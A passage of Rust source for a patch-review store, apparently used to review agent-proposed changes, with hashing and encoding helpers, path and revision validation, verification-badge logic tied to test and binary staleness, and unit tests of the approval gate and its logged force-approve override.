    let mut i = 0;
    while i + 3 <= data.len() {
        let n = ((data[i] as u32) << 16) | ((data[i + 1] as u32) << 8) | data[i + 2] as u32;
        out.push(TABLE[((n >> 18) & 63) as usize] as char);
        out.push(TABLE[((n >> 12) & 63) as usize] as char);
        out.push(TABLE[((n >> 6) & 63) as usize] as char);
        out.push(TABLE[(n & 63) as usize] as char);
        i += 3;
    }
    if i < data.len() {
        let rem = data.len() - i;
        let mut n = (data[i] as u32) << 16;
        if rem == 2 {
            n |= (data[i + 1] as u32) << 8;
        }
        out.push(TABLE[((n >> 18) & 63) as usize] as char);
        out.push(TABLE[((n >> 12) & 63) as usize] as char);
        if rem == 2 {
            out.push(TABLE[((n >> 6) & 63) as usize] as char);
            out.push('=');
        } else {
            out.push('=');
            out.push('=');
        }
    }
    out
}

fn sha256_hex(data: &[u8]) -> String {
    let mut h: [u32; 8] = [
        0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab,
        0x5be0cd19,
    ];
    const K: [u32; 64] = [
        0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4,
        0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe,
        0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f,
        0x4a7484aa, 0x5cb0a9dc, 0x76f988da, 0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7,
        0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc,
        0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
        0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070, 0x19a4c116,
        0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
        0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7,
        0xc67178f2,
    ];
    let bit_len = (data.len() as u64).wrapping_mul(8);
    let mut msg = data.to_vec();
    msg.push(0x80);
    while msg.len() % 64 != 56 {
        msg.push(0);
    }
    msg.extend_from_slice(&bit_len.to_be_bytes());
    for chunk in msg.chunks(64) {
        let mut w = [0u32; 64];
        for i in 0..16 {
            w[i] = u32::from_be_bytes(chunk[i * 4..i * 4 + 4].try_into().unwrap());
        }
        for i in 16..64 {
            let s0 = w[i - 15].rotate_right(7) ^ w[i - 15].rotate_right(18) ^ (w[i - 15] >> 3);
            let s1 = w[i - 2].rotate_right(17) ^ w[i - 2].rotate_right(19) ^ (w[i - 2] >> 10);
            w[i] = w[i - 16]
                .wrapping_add(s0)
                .wrapping_add(w[i - 7])
                .wrapping_add(s1);
        }
        let mut a = h;
        for i in 0..64 {
            let s1 = a[4].rotate_right(6) ^ a[4].rotate_right(11) ^ a[4].rotate_right(25);
            let ch = (a[4] & a[5]) ^ (!a[4] & a[6]);
            let t1 = a[7]
                .wrapping_add(s1)
                .wrapping_add(ch)
                .wrapping_add(K[i])
                .wrapping_add(w[i]);
            let s0 = a[0].rotate_right(2) ^ a[0].rotate_right(13) ^ a[0].rotate_right(22);
            let maj = (a[0] & a[1]) ^ (a[0] & a[2]) ^ (a[1] & a[2]);
            let t2 = s0.wrapping_add(maj);
            a[7] = a[6];
            a[6] = a[5];
            a[5] = a[4];
            a[4] = a[3].wrapping_add(t1);
            a[3] = a[2];
            a[2] = a[1];
            a[1] = a[0];
            a[0] = t1.wrapping_add(t2);
        }
        for i in 0..8 {
            h[i] = h[i].wrapping_add(a[i]);
        }
    }
    h.iter().map(|word| format!("{word:08x}")).collect()
}

/// Copies the regular file `rel` of `src_root` to the same path under `dst_root`, opened
/// with no symlink followed on the way (`crate::beneath`); a path that is no longer such
/// a file is an error.
fn copy_rel(src_root: beneath::Base, dst_root: &Path, rel: &str) -> std::io::Result<()> {
    let (mut from, meta) = match beneath::open(src_root, rel).map_err(|e| cannot_read(rel, e))? {
        beneath::Opened::File(file, meta) => (file, meta),
        beneath::Opened::Missing | beneath::Opened::Other => {
            return Err(cannot_read(
                rel,
                std::io::Error::new(
                    std::io::ErrorKind::NotFound,
                    "no longer a regular file of the tree",
                ),
            ))
        }
    };
    let to = dst_root.join(rel);
    if let Some(parent) = to.parent() {
        fs::create_dir_all(parent)?;
    }
    std::io::copy(&mut from, &mut fs::File::create(&to)?)?;
    // As `fs::copy` did: the copy keeps the file's permission bits (the exec bit).
    fs::set_permissions(&to, meta.permissions())?;
    Ok(())
}

fn write_json<T: Serialize + ?Sized>(path: &Path, value: &T) -> ReviewResult<()> {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent)?;
    }
    let tmp = path.with_extension("json.tmp");
    fs::write(&tmp, serde_json::to_vec_pretty(value)?)?;
    fs::rename(&tmp, path)?;
    Ok(())
}

fn sanitize_project_id(id: &str) -> ReviewResult<String> {
    let id = id.trim();
    let ok = !id.is_empty()
        && id.len() <= 64
        && !id.starts_with('.')
        && id
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'));
    if !ok {
        return Err(ReviewError::bad_request(
            "project_id must be 1..=64 of [A-Za-z0-9._-]",
        ));
    }
    Ok(id.to_string())
}

fn validate_git_rev(rev: &str) -> ReviewResult<()> {
    let ok = !rev.starts_with('-')
        && rev.len() <= 128
        && rev
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | '/' | '-' | '^' | '~'));
    if !ok {
        return Err(ReviewError::bad_request(
            "git_head must be a plain revision",
        ));
    }
    Ok(())
}

/// Project-relative path with `/` separators, or `None` if it escapes the root.
pub fn clean_rel(path: &str) -> Option<String> {
    if path.is_empty() || path.contains('\0') {
        return None;
    }
    let mut parts = Vec::new();
    for c in Path::new(path).components() {
        match c {
            Component::Normal(p) => parts.push(p.to_str()?.to_string()),
            Component::CurDir => {}
            _ => return None,
        }
    }
    (!parts.is_empty()).then(|| parts.join("/"))
}

fn now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

fn ir_node_map(ir: &IrGraph) -> BTreeMap<String, u64> {
    ir.nodes
        .values()
        .map(|n| (n.id.clone(), n.provenance.updated_at_unix_ms))
        .collect()
}

fn ir_diff_summary(base: &BTreeMap<String, u64>, target: &BTreeMap<String, u64>) -> IrDiffSummary {
    let added = target.keys().filter(|k| !base.contains_key(*k)).count();
    let removed = base.keys().filter(|k| !target.contains_key(*k)).count();
    let changed = target
        .iter()
        .filter(|(k, t)| base.get(*k).is_some_and(|b| b != *t))
        .count();
    IrDiffSummary {
        added_nodes: added,
        removed_nodes: removed,
        changed_nodes: changed,
        raw_patch_href: "/review/DIFF.ir.patch".into(),
    }
}

fn kind_str(kind: NodeKind) -> String {
    serde_json::to_value(kind)
        .ok()
        .and_then(|v| v.as_str().map(str::to_string))
        .unwrap_or_default()
}

fn prop_str(props: &BTreeMap<String, Value>, key: &str) -> Option<String> {
    props.get(key).and_then(|v| v.as_str()).map(str::to_string)
}

/// Scope IR tests and constraints to `active_project` while staying backward-compatible with
/// legacy untagged IR nodes that have no `project_id` property.
fn matches_project(props: &BTreeMap<String, Value>, active_project: Option<&str>) -> bool {
    let node_project = prop_str(props, "project_id")
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty());
    let active = active_project.map(str::trim).filter(|s| !s.is_empty());
    match (active, node_project.as_deref()) {
        (Some(a), Some(n)) => a == n,
        (Some(_), None) | (None, None) => true,
        (None, Some(_)) => false,
    }
}

pub fn test_items(
    ir: &IrGraph,
    active_project: Option<&str>,
    tree_hash: &str,
) -> Vec<TestResultItem> {
    let mut items: Vec<TestResultItem> = ir
        .nodes
        .values()
        .filter(|n| n.kind == NodeKind::Test && matches_project(&n.props, active_project))
        .map(|n| {
            let stamped = prop_str(&n.props, "tree_hash").unwrap_or_default();
            let binary = BinaryStamp::of_props(&n.props);
            TestResultItem {
                binary_stale: binary.as_ref().is_some_and(|b| ir.binary_stale(b)),
                binary,
                id: n.id.clone(),
                name: prop_str(&n.props, "name").unwrap_or_else(|| n.label.clone()),
                result: prop_str(&n.props, "result").unwrap_or_default(),
                source: prop_str(&n.props, "source").unwrap_or_default(),
                rev: n.props.get("rev").and_then(|v| v.as_u64()).unwrap_or(0) as u32,
                stale: stamped != tree_hash,
                tree_hash: stamped,
                detail: prop_str(&n.props, "detail"),
            }
        })
        .collect();
    items.sort_by(|a, b| {
        (a.stale || a.binary_stale)
            .cmp(&(b.stale || b.binary_stale))
            .then_with(|| b.rev.cmp(&a.rev))
            .then_with(|| a.id.cmp(&b.id))
    });
    items
}

fn has_live_proof(ir: &IrGraph, since_ms: u64) -> bool {
    ir.nodes
        .values()
        .any(|n| n.kind == NodeKind::Patch && n.provenance.updated_at_unix_ms >= since_ms)
}

fn is_pass(result: &str) -> bool {
    matches!(
        result.to_ascii_lowercase().as_str(),
        "pass" | "passed" | "ok" | "success"
    )
}

fn is_fail(result: &str) -> bool {
    matches!(
        result.to_ascii_lowercase().as_str(),
        "fail" | "failed" | "error" | "failure"
    )
}

/// Test nodes for this project whose stamp matches the live tree. A failure on
/// an older tree is stale and does not block a later projection. A rebuild alone never
/// clears one (#453): a failure on an older build of the binary keeps blocking until
/// the same test is recorded again on the current build (see [`live_tests`]).
fn current_failing_tests(ir: &IrGraph, project_id: &str, tree_hash: &str) -> Vec<String> {
    let tests = test_items(ir, Some(project_id), tree_hash);
    live_tests(&tests)
        .into_iter()
        .filter(|t| is_fail(&t.result))
        .map(|t| t.id.clone())
        .collect()
}

/// The tests that speak for the current tree: not tree-stale, and not superseded. A test
/// that ran on an older build of the binary (`binary_stale`, #453) is superseded only by
/// a test of the same name recorded on the current build; until then it still counts,
/// a failure as a failure. Binary staleness never relaxes the gate: it only adds.
fn live_tests(tests: &[TestResultItem]) -> Vec<&TestResultItem> {
    let rerun = |t: &TestResultItem| {
        tests.iter().any(|u| {
            // Same test, same binary path, on an identified current build.
            u.id != t.id
                && u.name == t.name
                && !u.stale
                && !u.binary_stale
                && u.binary.as_ref().is_some_and(|b| {
                    (b.build_id.is_some() || b.sha256.is_some())
                        && t.binary.as_ref().is_some_and(|tb| tb.path == b.path)
                })
        })
    };
    tests
        .iter()
        .filter(|t| !t.stale && (!t.binary_stale || !rerun(t)))
        .collect()
}

/// The binaries evidence came from (#453): those stamped on this project's tests of tree
/// `tree_hash`, on the cited nodes (stamped, or linked to their module), and, when there
/// is live proof since `since_ms`, the binary it was made on. Distinct.
fn evidence_binaries(
    ir: &IrGraph,
    project_id: &str,
    tree_hash: &str,
    cited: &[String],
    since_ms: u64,
) -> Vec<BinaryStamp> {
    let mut out: Vec<BinaryStamp> = Vec::new();
    let mut add = |b: BinaryStamp| {
        if !out.contains(&b) {
            out.push(b);
        }
    };
    for t in test_items(ir, Some(project_id), tree_hash) {
        if let (false, Some(b)) = (t.stale, t.binary) {
            add(b);
        }
    }
    for id in cited.iter().flat_map(|id| ir.resolve_evidence_id(id)) {
        let Some(n) = ir.nodes.get(&id) else {
            continue;
        };
        if let Some(b) = BinaryStamp::of_props(&n.props) {
            add(b);
        }
        let modules = ir
            .edges
            .values()
            .filter(|e| e.kind == EdgeKind::MapsTo && e.from == id)
            .filter_map(|e| ir.nodes.get(&e.to))
            .filter(|m| m.kind == NodeKind::Module);
        for m in modules {
            if let Some(path) = m.props.get("path").and_then(Value::as_str) {
                add(BinaryStamp {
                    path: path.to_string(),
                    build_id: prop_str(&m.props, "build_id"),
                    sha256: prop_str(&m.props, "sha256"),
                });
            }
        }
    }
    if has_live_proof(ir, since_ms) {
        if let Some(b) = ir.binary_stamp() {
            add(b);
        }
    }
    out
}

/// Each recorded binary with its path's current identity.
fn binary_refs(ir: &IrGraph, recorded: Vec<BinaryStamp>) -> Vec<BinaryRef> {
    recorded
        .into_iter()
        .map(|b| {
            let current = ir.current_binary_stamp(&b.path);
            BinaryRef {
                changed: current.as_ref().is_some_and(|c| c.differs_from(&b)),
                current,
                recorded: b,
            }
        })
        .collect()
}

fn plural(n: usize, word: &str) -> String {
    if n == 1 {
        format!("{n} {word}")
    } else {
        format!("{n} {word}s")
    }
}

/// Evidence-backed badge: failing > verified (live proof or passing current tests) > stale > unverified.
pub fn verification(
    tests: &[TestResultItem],
    live_proof: bool,
    rev: u32,
) -> (VerificationBadge, String) {
    // Failures count whatever build they ran on: a rebuild never clears one (#453).
    let live = live_tests(tests);
    let current: Vec<_> = live.iter().filter(|t| !t.binary_stale).collect();
    let failing = live.iter().filter(|t| is_fail(&t.result)).count();
    let passing = current.iter().filter(|t| is_pass(&t.result)).count();
    // Ran on the current tree, but on a build of the binary rebuilt since and not re-run
    // on the current one (#453): never counts toward verified.
    let older_binary = live.iter().filter(|t| t.binary_stale).count();
    let older_tree = tests.iter().filter(|t| t.stale).count();
    let mut stale_parts = Vec::new();
    if older_tree > 0 {
        stale_parts.push(format!("{} stale", plural(older_tree, "older test")));
    }
    if older_binary > 0 {
        stale_parts.push(format!(
            "{} on an older binary",
            plural(older_binary, "test")
        ));
    }
    let stale_note = if stale_parts.is_empty() {
        String::new()
    } else {
        format!(" ({})", stale_parts.join("; "))
    };
    if failing > 0 {
        let basis = format!(
            "{failing}/{} tests failing on rev {rev}{stale_note}",
            live.len()
        );
        return (VerificationBadge::Failing, basis);
    }
    // Stale (rebuilt) until re-run on the current build: live proof and other passes do
    // not outweigh a test whose result is for another build.
    if older_binary > 0 {
        return (
            VerificationBadge::Stale,
            format!(
                "stale (rebuilt): {} ran on an older build of the binary; re-run on the \
                 current build",
                plural(older_binary, "test")
            ),
        );
    }
    let mut parts = Vec::new();
    if live_proof {
        parts.push("Live proof".to_string());
    }
    if passing > 0 {
        parts.push(format!(
            "{passing}/{} tests passing on rev {rev}",
            current.len()
        ));
    }
    if !parts.is_empty() {
        return (
            VerificationBadge::Verified,
            format!("{}{stale_note}", parts.join(" + ")),
        );
    }
    let stale = older_tree;
    if stale > 0 {
        let latest = tests.iter().map(|t| t.rev).max().unwrap_or(0);
        return (
            VerificationBadge::Stale,
            format!(
                "{} ran on an older tree (latest on rev {latest})",
                plural(stale, "test")
            ),
        );
    }
    (
        VerificationBadge::Unverified,
        "No tests or live proof recorded yet".into(),
    )
}

fn build_provenance(
    record: Option<&RevisionRecord>,
    files: &[DiffFile],
    tests: &[TestResultItem],
    live_proof: bool,
    rev: u32,
    ir: &IrGraph,
) -> ProjectionProvenance {
    let (badge, basis) = verification(tests, live_proof, rev);
    let fallback = format!("{} changed", plural(files.len(), "file"));
    let Some(rec) = record else {
        return ProjectionProvenance {
            summary: fallback,
            rationale: String::new(),
            verification: badge,
            verification_basis: basis,
            model_confidence: None,
            ir_node_ids: Vec::new(),
            evidence_ops: Vec::new(),
            resolution: None,
        };
    };
    // Old revisions may cite address-keyed breakpoint ids (pre-#597): resolve them to the
    // per-id nodes at that address, once each.
    let mut cited = Vec::<String>::new();
    for id in rec
        .evidence_node_ids
        .iter()
        .flat_map(|id| ir.resolve_evidence_id(id))
    {
        if !cited.contains(&id) {
            cited.push(id);
        }
    }
    let chips = cited
        .iter()
        .filter_map(|id| ir.nodes.get(id))
        .map(|n| EvidenceChip {
            id: n.id.clone(),
            kind: kind_str(n.kind),
            label: n.label.clone(),
            flow: match n.kind {
                NodeKind::MemoryRegion
                | NodeKind::AddressRange
                | NodeKind::Patch
                | NodeKind::Variable => EvidenceFlow::Memory,
                _ => EvidenceFlow::Logic,
            },
        })
        .collect();
    let model_confidence = match (&rec.confidence, &rec.confidence_note) {
        (Some(c), Some(n)) => Some(format!("{c} - {n}")),
        (Some(c), None) => Some(c.clone()),
        (None, Some(n)) => Some(n.clone()),
        (None, None) => None,
    };
    ProjectionProvenance {
        summary: if rec.summary.is_empty() {
            fallback
        } else {
            rec.summary.clone()
        },
        rationale: rec.rationale.clone(),
        verification: badge,
        verification_basis: basis,
        model_confidence,
        ir_node_ids: chips,
        evidence_ops: rec.evidence_ops.clone(),
        resolution: rec.resolution.clone(),
    }
}

fn collect_evidence_ops(events: &[Value], since_ms: u64) -> Vec<OpChip> {
    let mut summaries: BTreeMap<&str, &str> = BTreeMap::new();
    for e in events {
        if e.get("type").and_then(|t| t.as_str()) == Some("op_started") {
            if let (Some(id), Some(s)) = (
                e.get("op_id").and_then(|v| v.as_str()),
                e.get("args_summary").and_then(|v| v.as_str()),
            ) {
                summaries.insert(id, s);
            }
        }
    }
    let mut chips: Vec<OpChip> = events
        .iter()
        .filter(|e| e.get("type").and_then(|t| t.as_str()) == Some("op_ended"))
        .filter(|e| {
            let status = e.get("status").and_then(|s| s.as_str()).unwrap_or("");
            let t1 = e.get("t1_unix_ms").and_then(|t| t.as_u64()).unwrap_or(0);
            let tool = e.get("tool").and_then(|t| t.as_str()).unwrap_or("");
            t1 >= since_ms
                && !matches!(status, "failed" | "error")
                && EVIDENCE_TOOLS.contains(&tool)
        })
        .filter_map(|e| {
            let op_id = e.get("op_id")?.as_str()?;
            let tool = e.get("tool")?.as_str()?;
            let summary = summaries
                .get(op_id)
                .filter(|s| !s.is_empty() && **s != "-")
                .map(|s| format!("{tool} {s}"))
                .unwrap_or_else(|| tool.to_string());
            Some(OpChip {
                op_id: op_id.to_string(),
                tool: tool.to_string(),
                summary,
            })
        })
        .collect();
    let excess = chips.len().saturating_sub(MAX_EVIDENCE_OPS);
    chips.drain(..excess);
    chips
}

pub fn constraint_items(ir: &IrGraph, active_project: Option<&str>) -> Vec<ConstraintItem> {
    ir.constraint_nodes()
        .into_iter()
        .filter(|n| {
            n.props.get("active").and_then(|v| v.as_bool()) != Some(false)
                && matches_project(&n.props, active_project)
        })
        .map(|n| ConstraintItem {
            id: n.id.clone(),
            key: prop_str(&n.props, "key").unwrap_or_else(|| {
                n.id.split_once(':')
                    .map(|(_, k)| k.to_string())
                    .unwrap_or_default()
            }),
            kind: if n.kind == NodeKind::IntentNote {
                ConstraintKind::Intent
            } else {
                ConstraintKind::Contract
            },
            text: prop_str(&n.props, "text").unwrap_or_default(),
            author: if n.provenance.author == "human" {
                ConstraintAuthor::Human
            } else {
                ConstraintAuthor::Agent
            },
            active: true,
            memory: n
                .props
                .get("memory")
                .and_then(|v| serde_json::from_value::<MemoryConstraintSpec>(v.clone()).ok()),
        })
        .collect()
}

pub fn constraints_hash(items: &[ConstraintItem]) -> String {
    let mut buf = Vec::new();
    for c in items {
        buf.extend_from_slice(c.id.as_bytes());
        buf.push(0);
        buf.extend_from_slice(c.text.as_bytes());
        buf.push(0);
        buf.push(if c.kind == ConstraintKind::Intent {
            b'i'
        } else {
            b'c'
        });
        if let Some(ref mem) = c.memory {
            buf.push(0);
            buf.extend_from_slice(serde_json::to_string(mem).unwrap_or_default().as_bytes());
        }
        buf.push(b'\n');
    }
    diff_engine::fnv_hex12(&buf)
}

/// Stable key for a human constraint created without one: text slug + 6-char content hash.
pub fn constraint_key_for(text: &str) -> String {
    let mut slug = String::new();
    for c in text.chars() {
        if slug.len() >= 24 {
            break;
        }
        if c.is_ascii_alphanumeric() {
            slug.push(c.to_ascii_lowercase());
        } else if !slug.ends_with('-') && !slug.is_empty() {
            slug.push('-');
        }
    }
    let slug = slug.trim_end_matches('-');
    let hash = &diff_engine::fnv_hex12(text.as_bytes())[..6];
    if slug.is_empty() {
        format!("h-{hash}")
    } else {
        format!("{slug}-{hash}")
    }
}

fn empty_view(ir: &IrGraph, snapshots: Vec<SnapshotMeta>, scope: DiffScope) -> ProjectionView {
    let (badge, basis) = verification(&[], false, 0);
    ProjectionView {
        project_id: String::new(),
        revision: 0,
        status: ProjectionStatus::Idle,
        etag: etag(0, ProjectionStatus::Idle, ""),
        updated_at_unix_ms: 0,
        ir_version: ir.version,
        tree_hash: String::new(),
        tree_sha256: String::new(),
        frozen: false,
        tree_tampered: false,
        base_unverified: false,
        git_unavailable: false,
        base_commit: None,
        skipped: SkippedPaths::default(),
        submodules_too_large: Vec::new(),
        working_tree_dirty: false,
        changed_since_proposed: Vec::new(),
        scope,
        base_rev: None,
        stats: DiffStats::default(),
        provenance: ProjectionProvenance {
            summary: "No projection yet".into(),
            rationale: String::new(),
            verification: badge,
            verification_basis: basis,
            model_confidence: None,
            ir_node_ids: Vec::new(),
            evidence_ops: Vec::new(),
            resolution: None,
        },
        files: Vec::new(),
        ir_diff_summary: IrDiffSummary {
            raw_patch_href: "/review/DIFF.ir.patch".into(),
            ..IrDiffSummary::default()
        },
        tests: Vec::new(),
        binaries: Vec::new(),
        binary_changed: false,
        snapshots,
        constraints: constraint_items(ir, None),
        history: Vec::new(),
    }
}

#[cfg(test)]
pub(crate) mod test_support {
    use std::path::PathBuf;
    use std::process::Command;
    use std::sync::atomic::{AtomicU64, Ordering};

    static SEQ: AtomicU64 = AtomicU64::new(0);

    pub fn scratch(name: &str) -> PathBuf {
        let n = SEQ.fetch_add(1, Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!("petard-{name}-{}-{n}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("scratch dir");
        dir
    }

    pub fn git_available() -> bool {
        Command::new("git")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
    }

    /// Scratch dir when `git` is installed; tests that need it skip otherwise.
    pub fn git_scratch(name: &str) -> Option<PathBuf> {
        if !git_available() {
            eprintln!("git not installed; skipping {name}");
            return None;
        }
        Some(scratch(name))
    }
}

#[cfg(test)]
mod tests {
    use super::test_support::scratch;
    use super::*;
    use crate::ir::{ConstraintSource, TestStamp};

    const FIXTURE_REV3: &str = include_str!("../../../fixtures/review/projection-rev3.json");
    const FIXTURE_DELTA: &str = include_str!("../../../fixtures/review/projection-rev3-delta.json");

    struct Env {
        workspace: PathBuf,
        review: PathBuf,
        root: PathBuf,
    }

    impl Env {
        fn new(name: &str) -> Self {
            let base = scratch(name);
            let workspace = base.join("workspace");
            let root = workspace.join("projects").join("p1");
            fs::create_dir_all(root.join("src")).unwrap();
            Self {
                review: base.join("review"),
                workspace,
                root,
            }
        }

        fn write(&self, rel: &str, text: &str) {
            let p = self.root.join(rel);
            fs::create_dir_all(p.parent().unwrap()).unwrap();
            fs::write(p, text).unwrap();
        }

        fn store(&self) -> ReviewStore {
            ReviewStore::new(&self.workspace, &self.review)
        }
    }

    fn c_source(bound: &str) -> String {
        let mut s = String::from(
            "#include <stdio.h>\n\nint sum_array(const int *a, int n) {\n    int total = 0;\n",
        );
        s.push_str(&format!(
            "    for (int i = 0; i {bound} n; i++) {{\n        total += a[i];\n    }}\n"
        ));
        s.push_str("    return total;\n}\n");
        s
    }

    fn args(summary: &str) -> ProposeArgs {
        ProposeArgs {
            summary: Some(summary.into()),
            evidence_node_ids: vec!["evidence:cited".into()],
            ..ProposeArgs::default()
        }
    }

    fn cited(summary: &str, ids: &[&str]) -> ProposeArgs {
        ProposeArgs {
            summary: Some(summary.into()),
            evidence_node_ids: ids.iter().map(|s| (*s).to_string()).collect(),
            ..ProposeArgs::default()
        }
    }

    fn reason(e: &ReviewError) -> &str {
        e.body.get("reason").and_then(|r| r.as_str()).unwrap_or("")
    }

    fn stamp_live(store: &mut ReviewStore) -> TestStamp {
        store.mark_dirty();
        let (rev, tree_hash) = store.test_stamp();
        TestStamp {
            source: Some("run_binary".into()),
            project_id: store.active_project_id().map(str::to_string),
            rev,
            tree_hash,
        }
    }

    #[test]
    fn project_refuses_empty_working_tree_diff() {
        let env = Env::new("review-gate-empty-diff");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        let err = store
            .propose(&ir, &[], &cited("no change", &["test:run-sealbox"]))
            .unwrap_err();
        assert_eq!((err.status, reason(&err)), (409, "empty_diff"));
        assert_eq!(store.latest_rev(), 0);
        assert!(!env.review.join("projects/p1/revs/rev-1").exists());
    }

    #[test]
    fn project_refuses_empty_evidence_node_ids() {
        let env = Env::new("review-gate-empty-evidence");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        env.write("src/a.c", &c_source("<"));
        let blank = ProposeArgs {
            summary: Some("fix bound".into()),
            evidence_node_ids: vec!["  ".into(), String::new()],
            ..ProposeArgs::default()
        };
        let err = store.propose(&ir, &[], &blank).unwrap_err();
        assert_eq!((err.status, reason(&err)), (409, "empty_evidence"));
        assert_eq!(store.latest_rev(), 0);
        let missing = ProposeArgs {
            summary: Some("fix bound".into()),
            ..ProposeArgs::default()
        };
        let err = store.propose(&ir, &[], &missing).unwrap_err();
        assert_eq!(reason(&err), "empty_evidence");
        assert!(!env.review.join("projects/p1/revs/rev-1").exists());
    }

    #[test]
    fn project_refuses_failing_test_on_current_revision() {
        let env = Env::new("review-gate-failing-test");
        env.write("src/a.c", &c_source("<="));
        let mut ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        env.write("src/a.c", &c_source("<"));
        let stamp = stamp_live(&mut store);
        let (id, _) = ir
            .record_test(
                "run-sealbox",
                "run sealbox",
                "fail",
                None,
                Some("exit 1"),
                &stamp,
            )
            .unwrap();
        let err = store
            .propose(&ir, &[], &cited("claimed fix", &[&id]))
            .unwrap_err();
        assert_eq!((err.status, reason(&err)), (409, "failing_tests"));
        assert_eq!(err.body["tests"], json!([id]));
        assert_eq!(store.latest_rev(), 0);
        assert!(!env.review.join("projects/p1/revs/rev-1").exists());
    }

    #[test]
    fn force_approve_accepts_refusals_the_normal_gate_keeps() {
        let env = Env::new("review-force-empty");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        let err = store.force_approve(&ir, None, None, None).unwrap_err();
        assert_eq!((err.status, reason(&err)), (409, "empty_diff"));
        assert_eq!(store.latest_rev(), 0);

        let env = Env::new("review-force-evidence");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        env.write("src/a.c", &c_source("<"));
        let blank = ProposeArgs {
            summary: Some("fix bound".into()),
            ..ProposeArgs::default()
        };
        let err = store.propose(&ir, &[], &blank).unwrap_err();
        assert_eq!(reason(&err), "empty_evidence");
        let ok = store
            .force_approve(&ir, None, Some("looked at it"), None)
            .unwrap();
        assert_eq!(ok["decision"], "approve");
        assert_eq!(ok["forced"], true);
        assert_eq!(ok["overrides"], json!(["empty_evidence"]));
        assert_eq!(ok["revision"], 1);
        assert_eq!(store.latest_rev(), 1);
        let again = store.force_approve(&ir, None, None, None).unwrap_err();
        assert_eq!(reason(&again), "not_proposed");

        let env = Env::new("review-force-failing");
        env.write("src/a.c", &c_source("<="));
        let mut ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        env.write("src/a.c", &c_source("<"));
        let stamp = stamp_live(&mut store);
        let (id, _) = ir
            .record_test(
                "run-sealbox",
                "run sealbox",
                "fail",
                None,
                Some("exit 1"),
                &stamp,
            )
            .unwrap();
        let err = store
            .propose(&ir, &[], &cited("claimed fix", &[&id]))
            .unwrap_err();
        assert_eq!(reason(&err), "failing_tests");
        let ok = store.force_approve(&ir, None, None, None).unwrap();
        assert_eq!(ok["overrides"], json!(["empty_evidence", "failing_tests"]));
        assert_eq!(store.latest_rev(), 1);
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(view.status, ProjectionStatus::Approved);

        let env = Env::new("review-force-stale");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        env.write("src/a.c", &c_source("<"));
        store.propose(&ir, &[], &args("fix bound")).unwrap();
        env.write("src/a.c", &c_source("!="));
        let err = store.approve(1, None, None).unwrap_err();
        assert_eq!(reason(&err), "stale");
        let wrong = store.force_approve(&ir, Some(9), None, None).unwrap_err();
        assert_eq!(
            (reason(&wrong), wrong.body["current_rev"].as_u64()),
            ("stale", Some(1))
        );
        let ok = store
            .force_approve(&ir, Some(1), Some("frozen tree"), None)
            .unwrap();
        assert_eq!(ok["forced"], true);
        assert_eq!(ok["overrides"], json!(["stale"]));
        assert_eq!(ok["note"], "frozen tree");
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(view.status, ProjectionStatus::Approved);
        assert!(view.working_tree_dirty);
        assert_eq!(
            reason(&store.approve(1, None, None).unwrap_err()),
            "not_proposed"
        );
    }

    #[test]
    fn delete_last_revision_restores_the_new_latest_status() {
        let env = Env::new("review-delete-status");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        env.write("src/a.c", &c_source("<"));
        store.propose(&ir, &[], &args("first")).unwrap();
        store.approve(1, None, None).unwrap();
        // Same tree: approved revisions are not reused, so rev 2 shares rev 1's tree hash.
        store.propose(&ir, &[], &args("second")).unwrap();
        assert_eq!(store.status(), ProjectionStatus::Proposed);

        let ok = store.delete_last_revision().unwrap();
        assert_eq!(ok["latest_rev"], 1);
        assert_eq!(ok["status"], "approved", "rev 1 keeps its own status");
        assert_eq!(store.status(), ProjectionStatus::Approved);
